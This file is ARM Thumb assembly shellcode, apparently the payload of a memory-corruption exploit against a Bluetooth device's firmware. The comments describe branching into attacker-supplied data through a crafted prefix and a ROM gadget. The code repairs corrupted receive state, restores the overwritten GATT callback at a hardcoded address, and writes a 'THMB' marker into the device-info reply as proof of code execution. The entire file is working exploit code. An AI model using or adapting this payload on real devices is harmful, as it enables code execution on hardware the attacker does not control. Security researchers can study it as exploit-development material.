.syntax unified
.thumb
.thumb_func
.global _start

/* Complete Thumb armprobe with the receive-cursor fix.
 *
 * Host prefix "e0 00 00" makes the halfword at value-1 decode as e000
 * (Thumb "b .+0") when the value pointer is odd, branching to value+3
 * == this routine. All constants are built from movs/lsls/adds: no
 * literal pool, so the code works at either odd-pointer alignment.
 *
 * Actions, in order:
 *   1. Fix the receive cursor (state->dest = P + 0x7F0) so the
 *      forwarded query's decode lands in safe staging instead of
 *      smashing the GATT callback slot and the globals behind it.
 *   2. Restore the stock GATT callback at 0x3F9284.
 *   3. Write "THMB" into the 22-byte device-info reply source.
 *   4. Patch the event (data = the appended 20-byte request, len = 20)
 *      and call the stock callback directly so the request is answered.
 *
 * Entry state (from the ROM gadget 0x2F8A6): r3 = value pointer V;
 * sp = dispatcher sp - 8 (gadget pushed {r3, lr});
 * lr = return into the gadget (Thumb).
 * Push 20 bytes {r4-r7, lr}; the event is at sp + 32.
 */
_start:
    push    {r4, r5, r6, r7, lr}
    /* r4 = 0x00405E2C (the receive state pointer global) */
    movs    r4, #0x40
    lsls    r4, r4, #8
    adds    r4, #0x5E
    lsls    r4, r4, #8
    adds    r4, #0x2C
    ldr     r4, [r4]              /* r4 = the receive state object */
    /* r5 = 0x00405E28 (the assembled packet buffer pointer global) */
    movs    r5, #0x40
    lsls    r5, r5, #8
    adds    r5, #0x5E
    lsls    r5, r5, #8
    adds    r5, #0x28
    ldr     r5, [r5]              /* r5 = P */
    /* r6 = 0x7F0 */
    movs    r6, #0x7F
    lsls    r6, r6, #4
    adds    r5, r6                /* r5 = P + 0x7F0 */
    /* fix the cursor: state->dest = P + 0x7F0 */
    str     r5, [r4, #0x14]
    /* r4 = 0x003F9284 (the GATT callback slot) */
    movs    r4, #0x3F
    lsls    r4, r4, #8
    adds    r4, #0x92
    lsls    r4, r4, #8
    adds    r4, #0x84
    /* r5 = 0x00082EE5 (the stock callback, Thumb entry).
     * Build most-significant byte first: 08 -> 082E -> 082EE5.
     * (The earlier port started from #0x82, which produced 0x00822EE5.) */
    movs    r5, #0x08
    lsls    r5, r5, #8
    adds    r5, #0x2E
    lsls    r5, r5, #8
    adds    r5, #0xE5
    /* restore the callback */
    str     r5, [r4, #0]
    /* r6 = 0x00405E10 (the reply marker source) */
    movs    r6, #0x40
    lsls    r6, r6, #8
    adds    r6, #0x5E
    lsls    r6, r6, #8
    adds    r6, #0x10
    /* r7 = "THMB" little-endian = 0x424D4854 (build MSB first) */
    movs    r7, #0x42
    lsls    r7, r7, #8
    adds    r7, #0x4D
    lsls    r7, r7, #8
    adds    r7, #0x48
    lsls    r7, r7, #8
    adds    r7, #0x54
    str     r7, [r6, #0]
    /* event patch: event = sp + 32; data = V + packet; len = 20 */
    add     r4, sp, #32
    movs    r1, r3                 /* r1 = the value pointer */
    adds    r1, #0                 /* PATCHED: +packet_offset by the builder */
    adds    r1, #0                 /* PATCHED: spare (stays #0) */
    str     r1, [r4, #16]          /* event->data */
    movs    r2, #20
    strh    r2, [r4, #12]          /* event->len */
    movs    r0, r4
    blx     r5                     /* call the stock callback (Thumb) */
    pop     {r4, r5, r6, r7, pc}
    nop                          /* padding for alignment */
packet:
    /* Host appends a CRC-valid 20-byte device-info request here. */
